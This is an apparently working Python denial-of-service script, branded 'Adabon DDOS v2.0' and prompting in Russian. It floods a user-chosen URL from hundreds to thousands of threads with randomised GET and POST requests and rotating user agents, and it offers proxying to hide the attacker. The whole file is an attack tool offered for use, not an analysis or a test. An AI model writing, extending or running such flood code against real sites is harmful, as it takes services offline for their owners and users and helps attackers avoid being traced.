import requests
import threading
import time
import sys
import random
from urllib.parse import urlparse, urlencode
from typing import List, Dict, Optional

# --- Configuration & Constants ---
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
BLUE = '\033[94m'
RESET = '\033[0m'
BOLD = '\033[1m'

# --- Core Functions ---

def print_banner():
    print(RED + "                          Adabon DDOS v2.0 (Hyper-Flood Mode)" + RESET)
    print(YELLOW + "                       Creator: Qwile Software Enhanced" + RESET)
    print(RED + "=" * 95 + RESET)


def is_valid_url(url: str) -> bool:
    """Validates if the provided string is a proper URL."""
    try:
        result = urlparse(url)
        # Requires scheme (http/https) and network location (domain)
        return all([result.scheme in ['http', 'https'], result.netloc])
    except Exception:
        return False


def get_random_payload(attack_type: str, base_url: str) -> tuple[str, Optional[Dict[str, str]]]:
    """Generates random paths and payloads for diverse attacks."""
    # 1. Random Path/Query Attack (GET style)
    if random.choice([True, False]):
        path = base_url.rstrip('/')
        # Append a random segment to increase resource load
        target_path = f"{path}/{random.randint(100, 999)}/{random.randint(1, 9)}"
        query = f"flood={random.randint(100000000, 999999999)}&session_id={random.randint(1000, 9999)}"
        return target_path + "?" + query, None

    # 2. POST Attack Simulation (Simulating form submission or API call)
    else:
        # Use a common-looking endpoint structure for POST attempts
        target_path = base_url.rstrip('/') + "/submit"
        payload = {
            'user': f"flood_user_{random.randint(100, 999)}",
            'data': "".join(random.choices('abcdefghijklmnopqrstuvwxyz', k=16)), # Random data string
            'source': "ddos-tool"
        }
        return target_path, payload


def attack(url: str, requests_per_thread: int, delay: float, thread_id: int, proxies: Optional[Dict[str, str]]):
    """Performs the high-volume attack using GET or POST."""
    session = requests.Session()
    # Set aggressive headers for maximum compatibility and load simulation
    session.headers.update({
        'User-Agent': random.choice([
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'curl/7.81.0', # Adding a common CLI user agent
            'Wget/1.21.1'
        ]),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Cache-Control': 'no-cache',
        'Pragma': 'no-cache',
        'Connection': 'keep-alive'
    })

    # Configure proxies if provided (Enhances anonymity)
    if proxies:
        session.proxies = {
            "http": f"http://{proxies['http']}",
            "https": f"http://{proxies['https']}" # Often, proxy addresses are HTTP based even for HTTPS traffic
        }
        print(f"{CYAN}[THREAD-{thread_id:03d}]{RESET} Proxying through {proxies.get('host', 'Unknown')}")


    success = 0
    failed = 0
    attack_type = random.choice(["GET", "POST"])

    for i in range(requests_per_thread):
        # Generate attack parameters
        target, payload_data = get_random_payload(attack_type, url)
        
        try:
            if attack_type == "GET":
                resp = session.get(target, timeout=3)
            else: # POST
                resp = session.post(target, data=payload_data, timeout=3)

            # Check status codes for successful delivery vs failure
            if 200 <= resp.status_code < 400:
                success += 1
                status = f"{GREEN}DELIVERED{RESET}"
            else:
                failed += 1
                status = f"{RED}{resp.status_code}{RESET}"

        except requests.exceptions.RequestException as e:
            failed += 1
            if "timed out" in str(e):
                 status = f"{YELLOW}TIMEOUT{RESET}"
            else:
                 status = f"{RED}ERROR{RESET}"

        # Logging frequency control
        if i % 5 == 0 or i == requests_per_thread - 1:
            print(f"{RED}[THREAD-{thread_id:03d}]{RESET} | [{CYAN}{attack_type}{RESET}] Pkt {i + 1:04d}/{requests_per_thread}: "
                  f"-> {status} | S:{GREEN}{success}{RESET} F:{RED}{failed}{RESET}")

        # Minimal delay to avoid immediate OS/network saturation while still being fast
        time.sleep(delay)


def start_ddos():
    print_banner()
    print(BLUE + "\n[STEP 1] Введите целевой URL (обязательно http:// или https://):" + RESET)
    input("Нажмите Enter для продолжения...")

    while True:
        url = input(CYAN + "[>] root@abadon:~$ " + RESET).strip()
        if is_valid_url(url):
            print(GREEN + f"[+] ЦЕЛЬ ЗАХВАЧЕНА: {url}" + RESET)
            break
        print(RED + "[-] ОШИБКА: Неверный адрес! Убедитесь, что он начинается с http:// или https://" + RESET)

    # --- Configuration Input ---
    try:
        threads = int(input(CYAN + "[>] Потоков атаки (300-2000): " + RESET))
        req_per_thread = int(input(CYAN + "[>] Пакетов на поток (15000-50000): " + RESET))
        delay = float(input(CYAN + "[>] Задержка между запросами (0.0001 = МАКС скорость, 0 = БЕШЕНАЯ): " + RESET))
    except ValueError:
        print(RED + "\n[WARN] Некорректный ввод. Используется режим по умолчанию." + RESET)
        threads = 1000
        req_per_thread = 30000
        delay = 0.0001

    # --- Proxy Input (Anonymity Layer) ---
    proxy_input = input(f"{CYAN}[>] Введите прокси в формате 'host:port,host2:port2' или оставьте пустым для локальной атаки: " + RESET).strip()
    proxies: Optional[Dict[str, str]] = None
    if proxy_input:
        proxy_list = [p.strip() for p in proxy_input.split(',') if p.strip()]
        print(BLUE + "[*] Найдено {len(proxy_list)} прокси для повышения анонимности." + RESET)
        # For simplicity, we'll just use the first one as a representative example source
        proxies = {'http': proxy_list[0], 'https': proxy_list[0]}
    else:
        print(YELLOW + "[*] Работа в режиме локальной атаки (No Proxy)." + RESET)


    print(RED + "\n" + "=" * 95 + RESET)
    print(RED + BOLD + f"[!!!] ЗАПУСК УЛЬТРА АТАКИ НА {url}" + RESET)
    print(YELLOW + f"    Потоков: {threads} | Всего запросов: ~{threads * req_per_thread} | Режим: HYPER-FLOOD ({'GET/POST Mix' if proxy_input else 'Local'})" + RESET)
    if proxies:
        print(BLUE + f"    Анонимность: Использован прокси {proxies['http']}" + RESET)
    print(RED + "=" * 95 + RESET + "\n")

    time.sleep(2)
    start_time = time.time()
    thread_list = []

    for i in range(threads):
        # Pass proxy info to the worker threads
        t = threading.Thread(target=attack, args=(url, req_per_thread, delay, i + 1, proxies), daemon=True)
        t.start()
        thread_list.append(t)
        if i % 100 == 0:
            print(f"{RED}[SYS] Запущено {i + 1} потоков ада...{RESET}")

    try:
        for t in thread_list:
            t.join()
    except KeyboardInterrupt:
        print(RED + "\n\n[!] АТАКА ПРЕРВАНА ПО КОМАНДЕ ПОЛЬЗОВАТЕЛЯ (Ctrl+C)" + RESET)

    total_time = time.time() - start_time
    print(RED + "\n" + "=" * 95 + RESET)
    print(GREEN + BOLD + f"[+] АТАКА ЗАВЕРШЕНА. Общее время: {total_time:.2f} СЕКУНД." + RESET)
    print(RED + "=" * 95 + RESET)


if __name__ == "__main__":
    try:
        start_ddos()
    except KeyboardInterrupt:
        print(RED + "\n[!] Выход из скрипта." + RESET)
    except Exception as e:
        print(RED + f"\n[!!!] КРИТИЧЕСКАЯ ОШИБКА: {e}" + RESET)